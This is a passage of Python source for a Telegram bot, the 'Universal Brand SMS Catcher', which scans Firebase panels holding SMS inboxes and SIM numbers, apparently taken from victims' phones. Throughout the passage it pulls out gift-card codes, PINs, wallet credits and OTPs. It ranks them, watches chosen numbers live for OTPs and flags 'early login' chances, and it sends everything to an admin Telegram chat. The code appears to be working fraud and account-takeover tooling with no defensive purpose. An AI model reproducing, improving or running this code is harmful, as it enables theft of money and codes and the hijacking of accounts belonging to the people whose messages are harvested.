    # BigCity / GoldDrop Bomber Filter: block promo codes without explicit ₹ value
    is_bigcity_promo = brand in ("BGCITY", "BIGCTY", "BIGCITY", "GOLDDP", "GOLDDROP") or ("golddropwins" in low)
    if is_bigcity_promo and amt is None and not trained_allow:
        return "BLOCK", 0, False, amt, payloads, links, "BigCity_Promo_NoValue"

    # Early-Login Opportunity Flag: Vijay Sales wallet credit OR Woohoo order confirmation
    is_early_login = (
        ("vijaysales" in low and ("wallet" in low or "added" in low))
        or ("woohoo" in low and ("order number is whwb" in low or "will be fulfilled shortly" in low))
    )

    if amt is not None and amt < min_val and not trained_allow and not is_early_login:
        with STATE_LOCK:
            CONFIG["stats"]["skipped_low"] = CONFIG["stats"].get("skipped_low", 0) + 1
        return "SKIP_LOW", 0, False, amt, payloads, links, f"LowVal(<₹{min_val:g})"

    has_strong_kw = any(kw in low for kw in REWARD_STRONG_KW)
    has_payload = bool(payloads)

    if not has_payload:
        return "BLOCK", 0, False, amt, payloads, links, "NoRedeemableCode"
    if not (trained_allow or brand in vip_set or has_strong_kw or is_early_login):
        return "BLOCK", 0, False, amt, payloads, links, "UnverifiedBrand"

    if not trained_allow and check_bomber_burst(brand, burst_lim):
        return "BLOCK", 0, False, amt, payloads, links, f"BomberBurstGuard:{brand}"

    if is_early_login:
        tier = 1
        cat = f"EARLY_LOGIN_ALERT (DLT:{brand})"
    elif trained_allow:
        tier = 0
        cat = "PRIORITY_TRAINED_SAMPLE"
    elif amt is not None and amt >= big_val:
        tier = 1
        cat = f"DLT:{brand}"
    elif amt is not None and amt >= mid_val:
        tier = 2
        cat = f"DLT:{brand}"
    else:
        tier = 3
        cat = f"DLT:{brand}"

    return "CAUGHT", tier, (trained_allow or is_early_login), amt, payloads, links, cat


# ==============================================================================
# 5. SMART WATCH FILTER (STRICT SAMPLE-ONLY DEFAULT + MAX-5 RECENT MODE)
# ==============================================================================
def check_watch_rate_limit(watch_term):
    now_t = time.time()
    dq = WATCH_RATE_TRACKER.setdefault(watch_term, deque(maxlen=20))
    while dq and (now_t - dq[0]) > 60.0:
        dq.popleft()
    if len(dq) >= 5:
        return False
    dq.append(now_t)
    return True


GENERIC_OTP_WORDS = {
    "your", "is", "the", "for", "code", "verification", "otp", "valid",
    "minutes", "mins", "min", "login", "sign", "signin", "to", "in",
    "and", "please", "do", "not", "share", "with", "anyone", "one", "time", "password"
}


def matches_watch_sample_strict(body, sample):
    """Requires both template similarity AND exact brand/domain anchor match (prevents JioSaavn/Zomato false hits)."""
    if not matches_trained_sample(body, sample):
        return False
    b_low = clean_invisible(body).lower()
    s_low = clean_invisible(sample).lower()
    # Extract domain/brand anchors from sample (e.g., woohoo, woohoo.in, vijaysales, vijay)
    s_words = [
        w for w in re.findall(r"[a-z]{4,}", s_low)
        if w not in GENERIC_OTP_WORDS and not re.fullmatch(r"[a-z0-9]{11}", w)
    ]
    if s_words:
        if not any(anchor in b_low for anchor in s_words):
            return False
    return True


def matches_live_watch(sender, phones_list, canon_dev_key, body, watches):
    if not watches:
        return ""
    txt = clean_invisible(body)
    if len(txt) < 6 or HEX_HASH_ONLY_RE.match(txt):
        return ""

    # Block bank/Aadhaar/telecom noise senders unless user explicitly typed that brand as watch term
    s_clean = re.sub(r"\s+", "", str(sender or "")).upper()
    dlt_m = STRICT_DLT_RE.match(s_clean)
    dlt_brand = dlt_m.group(1) if dlt_m else ""

    with STATE_LOCK:
        blk_set = set(str(x).upper() for x in CONFIG.get("blocked_senders", []))
        w_mode = CONFIG.get("watch_mode", "SAMPLE")
        w_samples = list(CONFIG.get("watch_samples", []))

    phones_str = " ".join(phones_list or [])
    haystack = f"{sender} {phones_str} {canon_dev_key} {txt}".lower()

    matched_watch = ""
    watched_by_brand = False
    for w_item in watches:
        w_s = str(w_item).strip().lower()
        if not w_s:
            continue
        w_digits = re.sub(r"\D", "", w_s)
        if len(w_digits) >= 10:
            if any(w_digits[-10:] == p[-10:] for p in (phones_list or [])):
                matched_watch = str(w_item)
                break
        elif w_s in haystack:
            matched_watch = str(w_item)
            watched_by_brand = True
            break

    if not matched_watch:
        return ""

    if dlt_brand and dlt_brand in blk_set and not watched_by_brand:
        return ""

    if w_mode == "SAMPLE":
        # Strict Sample-Only Mode: requires both template match AND brand/domain anchor match!
        if any(matches_watch_sample_strict(txt, ws) for ws in w_samples):
            return matched_watch
        return ""

    # RECENT mode: allows post-watch fresh SMS (up to 5 recent cap)
    return matched_watch


# ==============================================================================
# 6. MULTI-NODE FIREBASE SCANNER, ETAG RAM SAVER & DUAL-SIM PHONE EXTRACTOR
# ==============================================================================
def to_epoch(val):
    if val in (None, "", False):
        return None
    s = str(val).strip()
    if re.fullmatch(r"\d{10,13}", s):
        num = int(s)
        return (num / 1000.0) if num > 10**11 else float(num)
    return None


def get_sms_entries(dev_obj, latest_win):
    if not isinstance(dev_obj, dict):
        return []
    for sub_k in ("sms", "messages", "inbox", "sms_list", "logs", "received_sms"):
        sub = dev_obj.get(sub_k)
        if isinstance(sub, dict) and sub:
            return list(sub.items())[-latest_win:]
    vals = [v for v in list(dev_obj.values())[-5:] if isinstance(v, dict)]
    if vals and any(any(f in d for f in ("body", "message", "msg", "text", "smsBody", "content")) for d in vals):
        return list(dev_obj.items())[-latest_win:]
    return []


def extract_phones_from_node(dev_id, dev_obj, sms_entries):
    """Extracts real SIM1/SIM2 numbers while strictly ignoring forwarding/admin numbers."""
    found = []

    def _add_ph(val):
        m = PHONE_RE.search(str(val or ""))
        if m:
            p = m.group(1)
            if p not in found:
                found.append(p)

    _add_ph(dev_id)

    if isinstance(dev_obj, dict):
        # Pass 1: Explicit SIM / phone keys
        for k, v in dev_obj.items():
            kl = str(k).lower()
            if kl in IGNORE_DEV_KEYS or any(fk in kl for fk in FORWARDING_KEY_FRAGMENTS):
                continue
            if kl in REAL_SIM_KEYS and isinstance(v, (str, int, float)):
                _add_ph(v)
            elif isinstance(v, dict) and kl not in ("sms", "messages", "inbox", "sms_list", "logs"):
                for nk, nv in v.items():
                    nkl = str(nk).lower()
                    if nkl in IGNORE_DEV_KEYS or any(fk in nkl for fk in FORWARDING_KEY_FRAGMENTS):
                        continue
                    if nkl in REAL_SIM_KEYS and isinstance(nv, (str, int, float)):
                        _add_ph(nv)

        # Pass 2: Safe non-forwarding scalar fields if Pass 1 didn't find anything
        if not found:
            for k, v in dev_obj.items():
                kl = str(k).lower()
                if kl in IGNORE_DEV_KEYS or kl in ("sms", "messages", "inbox", "sms_list", "logs") or any(fk in kl for fk in FORWARDING_KEY_FRAGMENTS):
                    continue
                if isinstance(v, (str, int, float)):
                    _add_ph(v)

    # Pass 3: Recipient/SIM metadata inside recent SMS objects
    if not found:
        for _, msg in sms_entries[-5:]:
            if isinstance(msg, dict):
                for sk in ("to", "simNumber", "sim1", "sim2", "phone", "recipient", "deviceNumber", "address_to", "msisdn"):
                    _add_ph(msg.get(sk))

    return found[:2]


def is_strictly_online(dev_obj, sms_entries):
    """Strictly requires a timestamp within [-120s, +300s] of now (fixes IST future-offset bug)."""
    if not isinstance(dev_obj, dict):
        return False
    now_t = time.time()
    for tk in ("lastSeen", "last_seen", "updatedAt", "lastActive", "pingTime"):
        ep = to_epoch(dev_obj.get(tk))
        if ep and -120 <= (now_t - ep) <= ONLINE_WINDOW_SEC:
            return True
    for mk, msg in sms_entries[-2:]:
        ep_push = decode_firebase_push_ts(mk)
        if ep_push and -120 <= (now_t - ep_push) <= ONLINE_WINDOW_SEC:
            return True
        if isinstance(msg, dict):
            for mtk in ("timestamp", "time", "received_at", "ts", "dateSent", "createdAt", "timeMillis"):
                mep = to_epoch(msg.get(mtk))
                if mep and -120 <= (now_t - mep) <= ONLINE_WINDOW_SEC:
                    return True
    return False


def register_phone_location(key_str, panel_url, bucket, raw_dev_id):
    if not key_str:
        return
    with STATE_LOCK:
        if len(PHONE_LOCATIONS) >= MAX_PHONE_LOCATIONS and str(key_str) not in PHONE_LOCATIONS:
            return
        locs = PHONE_LOCATIONS.setdefault(str(key_str), set())
        if len(locs) < 40:
            locs.add((panel_url, bucket, str(raw_dev_id)))


def _seed_device_watch_inbox(sms_list, canon_dev_key):
    for _, mv in sms_list:
        if isinstance(mv, dict):
            snd = mv.get("sender") or mv.get("address") or ""
            bdy = mv.get("body") or mv.get("message") or mv.get("msg") or mv.get("text") or ""
            if bdy:
                digest = hashlib.sha1(f"{snd}|{canon_dev_key}|{bdy}".encode("utf-8", errors="ignore")).hexdigest()
                remember_watch_hash(digest)


def _process_device_record(p_idx, base_url, bucket, dev_id, dev_obj, resolved_phones, min_sms, latest_win, watches):
    sms_list = get_sms_entries(dev_obj, latest_win)
    if not sms_list and bucket != "messages":
        return [], []

    phones_list = resolved_phones or extract_phones_from_node(dev_id, dev_obj, sms_list)
    is_real_num = bool(phones_list)
    canon_dev_key = phones_list[0] if phones_list else str(dev_id)
    dev_short = str(dev_id)[:8] if (phones_list and phones_list[0] != str(dev_id)) else ""
    display_phone = " / ".join(phones_list) + (f" (ID:{dev_short})" if dev_short else "") if phones_list else f"ID:{str(dev_id)[:12]}"

    for ph in phones_list:
        register_phone_location(ph, base_url, bucket, dev_id)
    register_phone_location(str(dev_id), base_url, bucket, dev_id)

    now_ep = time.time()
    is_on = is_strictly_online(dev_obj, sms_list)
    wm_key = (p_idx, canon_dev_key)
    prev_wm = PANEL_DEV_WATERMARK.get(wm_key)

    last_k = str(sms_list[-1][0]) if sms_list else str(dev_id)
    second_last_k = str(sms_list[-2][0]) if len(sms_list) >= 2 else ""
    curr_wm = (last_k, second_last_k)
    PANEL_DEV_WATERMARK[wm_key] = curr_wm

    prev_dev = KNOWN_DEVICES.get(canon_dev_key)
    prev_active = prev_dev.get("last_active", 0.0) if prev_dev else 0.0
    KNOWN_DEVICES[canon_dev_key] = {
        "phones": phones_list,
        "real": is_real_num,
        "last_active": now_ep if is_on else prev_active
    }

    if len(sms_list) < min_sms:
        return [], []

    # Cycle #1 / First sight of panel or device: snapshot all 40 SMS & codes without alerting
    if not FIRST_SCAN_SEEDED or base_url not in SEEDED_PANELS or prev_wm is None:
        for _, mv in sms_list:
            if isinstance(mv, dict):
                snd = mv.get("sender") or mv.get("address") or ""
                bdy = mv.get("body") or mv.get("message") or mv.get("msg") or mv.get("text") or ""
                if bdy:
                    digest = hashlib.sha1(f"{snd}|{canon_dev_key}|{bdy}".encode("utf-8", errors="ignore")).hexdigest()
                    remember_msg_hash(digest)
                    remember_watch_hash(digest)
                    for p_tok in extract_codes_and_cards(bdy):
                        remember_reward_code(p_tok)
        if watches:
            SEEDED_WATCH_DEVS.add((base_url, str(dev_id)))
        return [], []

    if prev_wm == curr_wm:
        return [], []

    # If watch was turned ON after baseline, pre-seed this device's inbox on first watch sight
    watch_dev_key = (base_url, str(dev_id))
    if watches and watch_dev_key not in SEEDED_WATCH_DEVS:
        _seed_device_watch_inbox(sms_list, canon_dev_key)
        SEEDED_WATCH_DEVS.add(watch_dev_key)

    with STATE_LOCK:
        max_age_sec = int(CONFIG.get("max_sms_age_sec", 300))

    hits = []
    watch_hits = []

    for m_key, m in sms_list:
        if not isinstance(m, dict):
            continue
        sender = m.get("sender") or m.get("address") or ""
        body = m.get("body") or m.get("message") or m.get("msg") or m.get("text") or ""
        if not body:
            continue

        msg_hash = hashlib.sha1(f"{sender}|{canon_dev_key}|{body}".encode("utf-8", errors="ignore")).hexdigest()
        is_new_global = remember_msg_hash(msg_hash)

        if watches:
            w_match = matches_live_watch(sender, phones_list, canon_dev_key, body, watches)
            if w_match and remember_watch_hash(msg_hash):
                age_w, sms_rec_lbl, caught_lbl = parse_sms_timestamp(m, m_key, dev_obj)
                if (age_w is None or age_w <= WATCH_MAX_AGE_SEC) and check_watch_rate_limit(w_match):
                    watch_hits.append((w_match, sender, phones_list, dev_short, str(dev_id), base_url, body, sms_rec_lbl, caught_lbl))

        if not is_new_global:
            continue

        verdict, tier, is_prio, amt, payloads, links, reason = classify_brand_sms(sender, body)
        if verdict in ("BLOCK", "SKIP_LOW"):
            minor_reasons = ("UnverifiedBrand", "BomberBurstGuard", "LowVal", "BlockedBrand", "TrainedBlockSample")
            is_minor = any(reason.startswith(mr) for mr in minor_reasons)
            add_block_log(sender or "NUM", reason, body, phone=display_phone, is_near_miss=is_minor)
        elif verdict == "CAUGHT":
            age_sec, sms_rec_lbl, caught_lbl = parse_sms_timestamp(m, m_key, dev_obj)
            if age_sec is not None and age_sec > max_age_sec:
                with STATE_LOCK:
                    CONFIG["stats"]["stale_skipped"] = CONFIG["stats"].get("stale_skipped", 0) + 1
                continue

            fresh_payloads = [p for p in payloads if remember_reward_code(p)]
            if not fresh_payloads:
                with STATE_LOCK:
                    CONFIG["stats"]["dup_skipped"] = CONFIG["stats"].get("dup_skipped", 0) + 1
                continue

            pin_val = extract_pin(body)
            hits.append((tier, is_prio, sender, phones_list, dev_short, str(dev_id), base_url, amt, fresh_payloads, pin_val, links, body, sms_rec_lbl, caught_lbl, reason))

    return hits, watch_hits


def scan_single_panel(p_idx, base_url, min_sms, latest_win, watches):
    now_t = time.time()
    skip_info = PANEL_SKIP_UNTIL.get(base_url)
    if skip_info and now_t < skip_info.get("until", 0):
        return skip_info.get("status", "DEAD"), [], []

    with STATE_LOCK:
        block_dur = int(CONFIG.get("dead_block_sec", THREE_HOURS_SEC))

    all_hits = []
    all_watches = []
    found_active = False
    got_4xx = False

    try:
        # Step 1: Tiny shallow root-key check (never combine shallow=true with X-Firebase-ETag, as Firebase returns 400!)
        r1 = HTTP.get(f"{base_url}/.json?shallow=true", timeout=4.5)
        if r1.status_code in (401, 403, 404, 423):
            got_4xx = True
        elif r1.status_code == 200 and isinstance(r1.json(), dict) and r1.json():
            root_keys = set(r1.json().keys())
            buckets = [b for b in TARGET_BUCKETS if b in root_keys] or [""]

            bucket_maps = {}
            any_304 = False
            for b in buckets:
                path = f"/{b}.json" if b else "/.json"
                etag_key = f"{base_url}{path}"
                req_headers = {"X-Firebase-ETag": "true"}
                prev_etag = PANEL_ETAGS.get(etag_key)
                if FIRST_SCAN_SEEDED and base_url in SEEDED_PANELS and prev_etag:
                    req_headers["If-None-Match"] = prev_etag

                r2 = HTTP.get(base_url + path, headers=req_headers, timeout=6.5)
                if r2.status_code == 304:
                    any_304 = True
                    found_active = True
                    continue
                if r2.status_code == 400:
                    r2 = HTTP.get(base_url + path, timeout=6.5)
                if r2.status_code in (401, 403, 404, 423):
                    got_4xx = True
                    continue
                if r2.status_code != 200 or not isinstance(r2.json(), dict):
                    continue

                new_etag = r2.headers.get("ETag")
                if new_etag:
                    PANEL_ETAGS[etag_key] = new_etag

                nmap = r2.json()
                bucket_maps[b] = nmap
                for dev_id, dev_obj in nmap.items():
                    if str(dev_id) in IGNORE_DEV_KEYS or not isinstance(dev_obj, dict):
                        continue
                    sms_list = get_sms_entries(dev_obj, latest_win)
                    phs = extract_phones_from_node(dev_id, dev_obj, sms_list)
                    if phs and len(ID_TO_PHONES_CACHE) < MAX_ID_CACHE:
                        ID_TO_PHONES_CACHE[(base_url, str(dev_id))] = phs

            for b, nmap in bucket_maps.items():
                for dev_id, dev_obj in nmap.items():
                    if str(dev_id) in IGNORE_DEV_KEYS or not isinstance(dev_obj, dict):
                        continue
                    found_active = True
                    resolved_phs = ID_TO_PHONES_CACHE.get((base_url, str(dev_id)), [])
                    h, wh = _process_device_record(
                        p_idx, base_url, b or "root", dev_id, dev_obj, resolved_phs, min_sms, latest_win, watches
                    )
                    all_hits.extend(h)
                    all_watches.extend(wh)
    except Exception:
        pass

    if found_active:
        PANEL_SKIP_UNTIL.pop(base_url, None)
        SEEDED_PANELS.add(base_url)
        return "ACTIVE", all_hits, all_watches

    status_lbl = "DEAD" if got_4xx else "EMPTY"
    PANEL_SKIP_UNTIL[base_url] = {
        "until": now_t + block_dur,
        "status": status_lbl,
        "fails": (skip_info.get("fails", 0) if skip_info else 0) + 1
    }
    return status_lbl, [], []


# ==============================================================================
# 7. PRIORITY TELEGRAM SENDER, 8-HR DIGEST EXPORT & 1.2s INSTANT OTP WATCH
# ==============================================================================
LAST_TG_SEND_TS = 0.0
TG_SEND_LOCK = threading.Lock()


def send_tg(chat_id, text, reply_markup=None, is_priority=False):
    global LAST_TG_SEND_TS
    if not chat_id:
        return
    with TG_SEND_LOCK:
        min_gap = 0.12 if is_priority else 0.45
        elapsed = time.time() - LAST_TG_SEND_TS
        if elapsed < min_gap:
            time.sleep(min_gap - elapsed)

        payload = {
            "chat_id": chat_id,
            "text": text,
            "parse_mode": "HTML",
            "disable_web_page_preview": True
        }
        if reply_markup:
            payload["reply_markup"] = json.dumps(reply_markup)
        try:
            r = HTTP.post(f"{TG_API}/sendMessage", data=payload, timeout=10)
            if r.status_code == 429:
                retry_after = int(r.json().get("parameters", {}).get("retry_after", 5))
                time.sleep(min(retry_after, 15))
                HTTP.post(f"{TG_API}/sendMessage", data=payload, timeout=10)
            LAST_TG_SEND_TS = time.time()
        except Exception:
            pass


def send_8h_rewards_digest(chat_id, force=False):
    if not chat_id:
        return
    now_ep = time.time()
    cutoff = now_ep - EIGHT_HOURS_SEC
    with STATE_LOCK:
        last_rep = float(CONFIG.get("last_8h_report_ts", 0.0))
        if not force and (now_ep - last_rep) < EIGHT_HOURS_SEC:
            return
        CONFIG["last_8h_report_ts"] = now_ep
        items = [r for r in CONFIG.get("recent_rewards_8h", []) if float(r.get("ep", 0)) >= cutoff]

    fname = f"rewards_8h_{ist_now().strftime('%Y%m%d_%H%M')}.txt"
    lines = [
        "====================================================",
        " UNIVERSAL BRAND SMS CATCHER - LAST 8 HOURS DIGEST",
        f" Generated: {ist_now().strftime('%d %b %Y, %I:%M:%S %p IST')}",
        f" Total Rewards Caught (Last 8h): {len(items)}",
        "====================================================\n"
    ]
    if not items:
        lines.append("No new rewards caught in the last 8 hours.\n")
    else:
        for idx, it in enumerate(items, 1):
            lines.append(
                f"{idx}. Mobile/Dev: {it.get('phone', 'Unknown')}\n"
                f"   Sender    : {it.get('sender', '')}\n"
                f"   Code/Card : {it.get('code', '')}\n"
                f"   Value     : {it.get('value', 'N/A')}\n"
                f"   SMS Time  : {it.get('sms_dt', '')}\n"
                f"   Caught At : {it.get('caught_dt', '')}\n"
                f"   Link      : {it.get('link', '-')}\n"
                "----------------------------------------------------"
            )

    content = "\n".join(lines).encode("utf-8")
    try:
        HTTP.post(
            f"{TG_API}/sendDocument",
            data={
                "chat_id": chat_id,
                "caption": f"📊 <b>Last 8 Hours Reward + Mobile Digest</b>\n🎯 Total Caught: <code>{len(items)}</code>\n🕒 <code>{ist_str()}</code>",
                "parse_mode": "HTML"
            },
            files={"document": (fname, content, "text/plain")},
            timeout=15
        )
    except Exception:
        pass
    save_state()


def format_mobile_lines(phones_list, dev_short, raw_dev_id):
    id_suffix = f" (ID:{esc(dev_short)})" if dev_short else ""
    if len(phones_list) >= 2:
        return (
            f"📱 <b>SIM 1:</b> <code>{esc(phones_list[0])}</code> | "
            f"<b>SIM 2:</b> <code>{esc(phones_list[1])}</code>{id_suffix}\n"
        )
    elif len(phones_list) == 1:
        return f"📱 <b>Mobile:</b> <code>{esc(phones_list[0])}</code>{id_suffix}\n"
    return f"📱 <b>Dev ID:</b> <code>{esc(str(raw_dev_id)[:12])}</code>\n"


def format_tier_alert(tier, sender, phones_list, dev_short, raw_dev_id, panel_url, amt, payloads, pin_val, links, full_body, sms_rec_lbl="", caught_lbl="", category=""):
    if "EARLY_LOGIN_ALERT" in category:
        header = "🔑⚡ <b>EARLY LOGIN ALERT (WALLET / ORDER)!</b> ⚡🔑"
    elif tier == 0:
        header = "⚡💎 <b>PRIORITY TRAINED SAMPLE MATCH!</b> 💎⚡"
    elif tier == 1:
        header = "🚨🔴 <b>HIGH VALUE GIFT / CREDIT!</b> 🔴🚨"
    elif tier == 2:
        header = "🟡⭐ <b>MID-VALUE GIFT / VOUCHER!</b> ⭐🟡"
    else:
        header = "🟢🎁 <b>GIFT CARD / SITE CREDIT CAUGHT!</b> 🎁🟢"

    mob_line = format_mobile_lines(phones_list, dev_short, raw_dev_id)
    short_p = panel_url.replace("https://", "").split(".")[0]
    panel_line = f"📡 <b>Panel:</b> <code>{esc(short_p)}</code>\n"
    val_line = f"💰 <b>Value:</b> <code>₹{amt:g}</code>\n" if amt is not None else ""
    code_blocks = ", ".join(f"<code>{esc(p)}</code>" for p in payloads)
    code_line = f"🎟️ <b>Code/Card:</b> {code_blocks}\n" if payloads else ""
    pin_line = f"🔐 <b>PIN:</b> <code>{esc(pin_val)}</code>\n" if pin_val else ""
    link_line = f"🔗 <b>Link:</b> {esc(links[0])}\n" if links else ""
    sms_dt_line = f"📩 <b>SMS Date/Time:</b> <code>{esc(sms_rec_lbl)}</code>\n"
    caught_dt_line = f"⚡ <b>Bot Caught:</b> <code>{esc(caught_lbl or ist_str())}</code>\n"
    cat_line = f"🏷️ <b>Source:</b> <code>{esc(category)}</code>\n" if category else ""

    return (
        f"{header}\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🏷️ <b>Sender:</b> <code>{esc(sender)}</code>\n"
        f"{mob_line}{panel_line}"
        f"{sms_dt_line}{caught_dt_line}{cat_line}{val_line}{code_line}{pin_line}{link_line}"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"📩 <b>Full Original SMS:</b>\n"
        f"<code>{esc(full_body[:1500])}</code>"
    )


def main_keyboard():
    mode_lbl = "🖥️ Mode: RENDER (512MB)" if CONFIG.get("run_mode") == "RENDER" else "🖥️ Mode: GITHUB (7GB)"
    return {
        "keyboard": [
            [{"text": "▶️ Start Catcher"}, {"text": "🛑 Stop Catcher"}],
            [{"text": "📊 Live Stats"}, {"text": "📜 Snipe & Block Logs"}],
            [{"text": "📩 Live SMS / OTP Watch"}, {"text": "🔕 Clear Watch"}],
            [{"text": "📈 Top Reward Sites"}, {"text": "🧪 Train Sample"}],
            [{"text": mode_lbl}, {"text": "⭐ VIP Senders"}],
            [{"text": "⚙️ Settings"}]
        ],
        "resize_keyboard": True
    }


def settings_keyboard():
    return {
        "keyboard": [
            [{"text": "🔥 Add Firebase Address"}, {"text": "☁️ Set Cloud URL"}],
            [{"text": "⏰ Schedule ON/OFF"}, {"text": "🚫 Blocked Senders"}],
            [{"text": "📦 Backup & Export"}, {"text": "🔄 Reset Caches"}],
            [{"text": "🔙 Back to Main"}]
        ],
        "resize_keyboard": True
    }


def build_stats_text():
    now_t = time.time()
    ram_mb = get_ram_mb()
    with STATE_LOCK:
        st = dict(CONFIG.get("stats", {}))
        panels = list(CONFIG.get("panels", []))
        th = CONFIG.get("threads", 85)
        lat_w = CONFIG.get("latest_window", 40)
        s_on = CONFIG.get("sched_on", False)
        s_st = CONFIG.get("sched_start", 14)
        s_en = CONFIG.get("sched_end", 22)
        watches = list(CONFIG.get("live_watches", []))
        w_mode = CONFIG.get("watch_mode", "SAMPLE")
        allow_cnt = len(CONFIG.get("allow_samples", []))
        mode_str = CONFIG.get("run_mode", "GITHUB")
        r8_cnt = len([r for r in CONFIG.get("recent_rewards_8h", []) if float(r.get("ep", 0)) >= (now_t - EIGHT_HOURS_SEC)])

    total_devs = len(KNOWN_DEVICES)
    real_nums = sum(1 for v in KNOWN_DEVICES.values() if v.get("real"))
    online_devs = sum(1 for v in KNOWN_DEVICES.values() if -120 <= (now_t - v.get("last_active", 0.0)) <= ONLINE_WINDOW_SEC)
    offline_devs = max(0, total_devs - online_devs)

    blocked_3h_cnt = sum(1 for p in panels if PANEL_SKIP_UNTIL.get(p, {}).get("until", 0) > now_t)
    active_cnt = max(0, len(panels) - blocked_3h_cnt)

    eng_lbl = "🟢 RUNNING" if ENGINE_RUNNING else "🔴 STOPPED"
    win_lbl = f"{int(s_st):02d}:00–{int(s_en):02d}:00 IST" if s_on else "OFF (24/7)"
    w_lbl = f"{', '.join(watches)} [{w_mode}]" if watches else "None"

    return (
        f"🎁 <b>Universal Brand SMS Catcher (v8.4)</b>\n"
        f"<i>({ist_str()})</i>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"⚡ <b>Engine:</b> {eng_lbl} | 🧠 <b>RAM:</b> <code>{ram_mb:.1f} MB</code> ({mode_str})\n"
        f"🔄 <b>Live Activity:</b> <code>{esc(CURRENT_ACTION)}</code>\n"
        f"⏰ <b>Window:</b> <code>{win_lbl}</code> | <b>Last Speed:</b> <code>{LAST_CYCLE_SEC:.1f}s</code>\n"
        f"📱 <b>Unique Devices:</b> <code>{total_devs}</code> (🟢 Live On: <code>{online_devs}</code> | ⚫ Off: <code>{offline_devs}</code> | 📞 Nums: <code>{real_nums}</code>)\n"
        f"⚙️ <b>Threads:</b> <code>{th}</code> | <b>Latest SMS:</b> <code>{lat_w}</code> | <b>Codes Seen:</b> <code>{len(SEEN_REWARD_CODE_SET)}</code>\n"
        f"🔥 <b>Panels ({len(panels)}):</b> ✅ Active: <code>{active_cnt}</code> | 🧊 3h-Blocked: <code>{blocked_3h_cnt}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━\n"
        f"🎯 <b>Caught:</b> <code>{st.get('caught', 0)}</code> (💎 Prio: <code>{st.get('priority_caught', 0)}</code> | 🚨 T1: <code>{st.get('t1', 0)}</code> | 🟡 T2: <code>{st.get('t2', 0)}</code> | 🟢 T3: <code>{st.get('t3', 0)}</code>)\n"
        f"📄 <b>Last 8h Digest Queue:</b> <code>{r8_cnt}</code> rewards (Auto <code>.txt</code> every 8h | <code>EXPORT_8H</code>)\n"
        f"🛡️ <b>Blocked:</b> <code>{st.get('blocked', 0)}</code> (🎭 Spoof: <code>{st.get('spoof_blocked', 0)}</code> | ♻️ Dup: <code>{st.get('dup_skipped', 0)}</code>)\n"
        f"🧪 <b>Trained Samples:</b> <code>{allow_cnt}</code> | 📩 <b>Watch:</b> <code>{esc(w_lbl)}</code>\n"
        f"📡 <b>Scans Done:</b> <code>{SCAN_COUNT}</code> | ☁️ <b>Sync:</b> <code>{esc(LAST_CLOUD_SYNC)}</code>"
    )


def in_schedule_window():
    with STATE_LOCK:
        if not CONFIG.get("sched_on", False):
            return True
        st = int(CONFIG.get("sched_start", 14))
        en = int(CONFIG.get("sched_end", 22))
    hr = ist_now().hour
    if st <= en:
        return st <= hr < en
    return hr >= st or hr < en


def seed_watch_number_existing_sms(watch_term):
    """Pre-seeds all existing inbox SMS for a newly watched number so old messages NEVER flood."""
    w_clean = re.sub(r"\D", "", str(watch_term))
    lookup_key = w_clean[-10:] if len(w_clean) >= 10 else str(watch_term).strip()
    with STATE_LOCK:
        locs = list(PHONE_LOCATIONS.get(lookup_key, set()))
        latest_win = int(CONFIG.get("latest_window", 40))

    for panel_url, bucket, raw_dev_id in locs[:15]:
        try:
            node_path = f"/{bucket}/{raw_dev_id}.json" if bucket and bucket != "root" else f"/{raw_dev_id}.json"
            r = HTTP.get(panel_url + node_path, timeout=3.0)
            if r.status_code != 200 or not isinstance(r.json(), dict):
                continue
            dev_obj = r.json()
            sms_list = get_sms_entries(dev_obj, latest_win)
            phs = ID_TO_PHONES_CACHE.get((panel_url, raw_dev_id)) or extract_phones_from_node(raw_dev_id, dev_obj, sms_list)
            canon_k = phs[0] if phs else str(raw_dev_id)
            _seed_device_watch_inbox(sms_list, canon_k)
            SEEDED_WATCH_DEVS.add((panel_url, str(raw_dev_id)))
        except Exception:
            pass


def _poll_single_watch_target(panel_url, bucket, raw_dev_id, latest_win, watches):
    try:
        node_path = f"/{bucket}/{raw_dev_id}.json" if bucket and bucket != "root" else f"/{raw_dev_id}.json"
        r = HTTP.get(panel_url + node_path, timeout=2.5)
        if r.status_code != 200 or not isinstance(r.json(), dict):
            return
        dev_obj = r.json()
        sms_list = get_sms_entries(dev_obj, latest_win)
        phs = ID_TO_PHONES_CACHE.get((panel_url, raw_dev_id)) or extract_phones_from_node(raw_dev_id, dev_obj, sms_list)
        canon_k = phs[0] if phs else str(raw_dev_id)
        dev_sh = str(raw_dev_id)[:8] if (phs and phs[0] != str(raw_dev_id)) else ""

        watch_dev_key = (panel_url, str(raw_dev_id))
        if watch_dev_key not in SEEDED_WATCH_DEVS:
            _seed_device_watch_inbox(sms_list, canon_k)
            SEEDED_WATCH_DEVS.add(watch_dev_key)
            return

        mob_line_w = format_mobile_lines(phs, dev_sh, raw_dev_id).rstrip("\n")

        for m_key, m in sms_list[-5:]:
            if not isinstance(m, dict):
                continue
            snd = m.get("sender") or m.get("address") or ""
            bdy = m.get("body") or m.get("message") or m.get("msg") or m.get("text") or ""
            if not bdy:
                continue

            w_match = matches_live_watch(snd, phs, canon_k, bdy, watches)
            if not w_match:
                continue

            mh = hashlib.sha1(f"{snd}|{canon_k}|{bdy}".encode("utf-8", errors="ignore")).hexdigest()
            if not remember_watch_hash(mh):
                continue

            age_s, sms_rec_lbl, caught_lbl = parse_sms_timestamp(m, m_key, dev_obj)
            if age_s is not None and age_s > WATCH_MAX_AGE_SEC:
                continue
            if not check_watch_rate_limit(w_match):
                continue

            otp_nums = OTP_CODE_RE.findall(bdy)
            otp_blocks = ", ".join(f"<code>{esc(o)}</code>" for o in otp_nums[:3])
            otp_badge = f"🔑 <b>OTP/Code:</b> {otp_blocks}\n" if otp_nums else ""
            short_p = panel_url.replace("https://", "").split(".")[0]

            send_tg(
                ADMIN_CHAT_ID,
                f"⚡📩 <b>INSTANT OTP / LIVE SMS MATCH!</b>\n"
                f"━━━━━━━━━━━━━━━━━━━━\n"
                f"🏷️ <b>Sender:</b> <code>{esc(snd or 'UNKNOWN')}</code>\n"
                f"{mob_line_w} | 📡 <code>{esc(short_p)}</code>\n"
                f"{otp_badge}"
                f"📩 <b>SMS Date/Time:</b> <code>{esc(sms_rec_lbl)}</code>\n"
